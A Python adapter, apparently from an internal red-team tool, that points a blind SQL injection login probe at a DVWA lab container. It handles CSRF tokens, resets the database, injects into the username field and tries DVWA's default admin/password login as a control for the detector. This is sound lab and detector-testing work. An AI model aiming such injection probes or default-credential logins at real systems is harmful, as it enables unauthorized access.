"""DVWA login adapter for sqli_blind.run()'s `login` parameter (2026-12-24, unseen-target
follow-up to docs/evidence/red/2026-12-24_unseen-target-dvwa.md).

Not part of services/red/red/domains/web/ on purpose: this is a lab-target-specific adapter,
the same kind of thing `session.py`'s own `_juice_login` is, just for an unseen target and
kept out of the main package since DVWA is a one-off demo, not a wired-in lab target (see
docker-compose.yml's `dvwa` service comment). `sqli_blind.py` itself only changed to accept
this adapter as a parameter (`login=`); its SQLi judging (`judge_login`, `_has_auth_token`)
is untouched.

Usage (inside the triad-red-api image, attached to the triad_lab_targets network, same
method used for PR #200's probe):

    docker compose --profile red build red-api
    docker run --rm --network triad_lab_targets \
        -v "<this services/red dir, or just this file>:/probe:ro" \
        --entrypoint python triad-red-api:latest /probe/unseen_target_dvwa_login.py

Run from inside the checkout (so `red` is importable) with PYTHONPATH=/app, or copy this file
next to a checkout of services/red and run it with /app on sys.path, as the module docstring
of the PR #200 probe script did.
"""

import re
import sys
from pathlib import Path

if "/app" not in sys.path and Path("/app").is_dir():
    sys.path.insert(0, "/app")  # triad_common and red live here in the triad-red-api image

from red.adapters.http import HttpResult, HttpTool  # noqa: E402
from red.domains.web import sqli_blind  # noqa: E402
from red.scope import ScopeGuard  # noqa: E402

TOKEN_RE = re.compile(r"name=['\"]user_token['\"] value=['\"]([0-9a-f]+)['\"]")


def _token(text: str) -> str | None:
    match = TOKEN_RE.search(text)
    return match.group(1) if match else None


def ensure_db(http: HttpTool, base_url: str) -> None:
    """DVWA needs its database created once before login works at all. Idempotent: if it is
    already set up, `setup.php` says so and this does nothing further."""
    base = base_url.rstrip("/")
    page = http.request("GET", base + "/setup.php")
    if "setup ok" in page.text.lower() or "database has been created" in page.text.lower():
        return
    token = _token(page.text)
    http.request("POST", base + "/setup.php", data={"create_db": "Create / Reset Database", "user_token": token or ""})


def dvwa_login_attempt(http: HttpTool, base_url: str, payload: str) -> HttpResult:
    """`LoginAttempt` for `sqli_blind.run(..., login=dvwa_login_attempt)`: DVWA's real HTML
    `login.php` form (`username`/`password` fields, a CSRF `user_token` fetched fresh on each
    attempt), instead of Juice Shop's JSON `/rest/user/login`.

    `payload` goes into the `username` field -- the one sqli_blind.py injects (TRUE_PAYLOAD /
    FALSE_PAYLOAD). `password` is fixed, the same way sqli_blind.py only ever injects one
    field against Juice Shop too.
    """
    base = base_url.rstrip("/")
    get_result = http.request("GET", base + "/login.php")
    token = _token(get_result.text)
    return http.request(
        "POST", base + "/login.php",
        data={"username": payload, "password": "x", "user_token": token or "", "Login": "Login"},
    )


def _real_login(http: HttpTool, base_url: str, username: str, password: str) -> HttpResult:
    """Not the `LoginAttempt` used by `run()` -- a real (non-injected) login, used only below
    to check whether ANY signal tells a genuine success from a genuine failure on DVWA."""
    base = base_url.rstrip("/")
    get_result = http.request("GET", base + "/login.php")
    token = _token(get_result.text)
    return http.request(
        "POST", base + "/login.php",
        data={"username": username, "password": password, "user_token": token or "", "Login": "Login"},
    )


if __name__ == "__main__":
    dvwa = sys.argv[1] if len(sys.argv) > 1 else "http://172.30.0.60"
    run_id = "EXR-20261224-DVWAGEN"

    with HttpTool(run_id, guard=ScopeGuard()) as http:
        print("Step 1: ensure DVWA's database exists")
        ensure_db(http, dvwa)

        print("\nStep 2: sqli_blind.run(), core unchanged, login=dvwa_login_attempt")
        finding = sqli_blind.run(http, base_url=dvwa, login=dvwa_login_attempt)
        print("  run() ->", finding)

    print("\nStep 3 (control): does ANY signal tell a REAL login success from a REAL failure "
          "on DVWA, independent of whether the SQLi payload itself bypasses anything?")
    with HttpTool(run_id + "B", guard=ScopeGuard()) as http:
        success = _real_login(http, dvwa, "admin", "password")   # DVWA's own documented default account
        failure = _real_login(http, dvwa, "admin", "definitely-wrong")
        for label, result in (("real success (admin/password)", success), ("real failure (admin/wrong)", failure)):
            print(f"  {label}: status={result.status} location={result.headers.get('location')} "
                  f"'authentication' in body: {'authentication' in result.text.lower()}")
        verdict, proof = sqli_blind.judge_login(success, failure)
        print("  judge_login(real success, real failure) ->", verdict, "| observed:", proof.observed)
        print("  (the only real difference is the Location header -- index.php vs login.php -- which")
        print("   _has_auth_token never looks at, because it only checks for the literal word")
        print("   'authentication' in the body, a detail of Juice Shop's JSON reply)")
